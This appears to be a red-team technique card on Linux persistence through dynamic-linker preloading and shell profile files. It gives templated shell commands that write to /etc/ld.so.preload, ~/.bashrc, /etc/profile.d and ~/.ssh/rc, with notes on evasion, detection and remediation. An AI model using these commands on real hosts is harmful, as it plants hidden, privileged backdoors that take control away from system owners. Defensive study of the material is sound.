---
id: PERS-LINUX-LDPRELOAD-PROFILE
title: "Linux Dynamic Linker and Shell Profile Hijacking (LD_PRELOAD, .bashrc, profile.d)"
category: persistence
attack: ["T1574.006", "T1546.004"]
platforms: ["linux"]
tags: ["ld_preload", "bashrc", "profile.d", "linux", "shared-object"]
tools: ["gcc", "bash", "ld.so"]
risk: medium
---
# Linux Dynamic Linker and Shell Profile Hijacking (LD_PRELOAD, .bashrc, profile.d)

> **ATT&CK:** T1574.006, T1546.004 · **Category:** Persistence · **Platforms:** linux · **OPSEC risk:** medium

## Overview

Two complementary Linux persistence families: hijacking the dynamic linker so a malicious shared object is loaded into processes (system-wide via /etc/ld.so.preload, or per-user via the LD_PRELOAD variable), and modifying shell init files (/etc/profile.d, ~/.bashrc, ~/.bash_profile, ~/.ssh/rc) so a command runs whenever a shell or login occurs. ld.so.preload persistence runs with the privileges of every launched process (root for system daemons) and is a classic userland-rootkit vector, while profile/rc backdoors re-trigger a payload on each interactive or SSH session without requiring root.

## Commands

```bash
# System-wide: the linker injects <LIB>.so into every dynamically-linked process at launch (root-level, classic rootkit vector).
gcc -shared -fPIC -nostartfiles -o /usr/local/lib/<LIB>.so <SRC>.c && echo '/usr/local/lib/<LIB>.so' >> /etc/ld.so.preload
# Per-user, unprivileged: the library is injected into commands launched from that user's interactive bash sessions.
echo 'export LD_PRELOAD=/home/<USER>/.cache/<LIB>.so' >> ~/.bashrc
# Scripts in /etc/profile.d run for every interactive login shell (all users) at logon.
printf '%s\n' '#!/bin/sh' '<COMMAND>' > /etc/profile.d/<NAME>.sh && chmod +x /etc/profile.d/<NAME>.sh
# Launches a detached payload each time the user opens an interactive shell; ~/.zshrc, ~/.bash_profile and ~/.profile cover other shells/login types.
printf '\n(setsid nohup <COMMAND> >/dev/null 2>&1 &)\n' >> ~/.bashrc
# ~/.ssh/rc executes on every incoming SSH session, even when a forced command is configured — a reliable remote trigger.
echo '<COMMAND>' >> ~/.ssh/rc
# Enumerate/hunt linker-preload and profile persistence artifacts.
cat /etc/ld.so.preload 2>/dev/null; echo "$LD_PRELOAD"; ls -la /etc/profile.d/; grep -RnoE 'LD_PRELOAD' /etc /home 2>/dev/null
```

## Detection & OPSEC

/etc/ld.so.preload is a textbook rootkit indicator checked by rkhunter, chkrootkit, AV/EDR and file-integrity monitors (AIDE/Tripwire) — its mere presence is suspicious on most hosts. auditd watch rules (-w /etc/ld.so.preload -p wa, -w /etc/profile.d/ -p wa, and the per-user rc files) capture modification, and a process's injected library is visible in /proc/<pid>/maps and /proc/<pid>/environ. .bashrc/.ssh/rc backdoors only fire on interactive/SSH sessions (low volume) but each new shell spawning an unexpected detached child is anomalous parentage EDR flags. A faulty preload library can also crash processes and draw attention. Moderately noisy where FIM/auditd exist; stealthier on unmonitored hosts.

## Remediation

Apply FIM plus auditd watch rules on /etc/ld.so.preload, /etc/ld.so.conf(.d), /etc/profile, /etc/profile.d/, /etc/bash.bashrc and per-user ~/.bashrc, ~/.bash_profile, ~/.profile and ~/.ssh/rc, alerting on any change. Run rkhunter/chkrootkit and verify shared-library integrity against package manifests (rpm -Va, debsums). Restrict write access to system profile directories to root, deploy EDR that inspects process environment/LD_PRELOAD, and use AppArmor/SELinux to constrain which libraries sensitive binaries may load. Remove offending ld.so.preload entries and libraries and restore shell rc/profile files from a trusted baseline.

## References

- https://attack.mitre.org/techniques/T1574/006/
- https://attack.mitre.org/techniques/T1546/004/
- https://man7.org/linux/man-pages/man8/ld.so.8.html

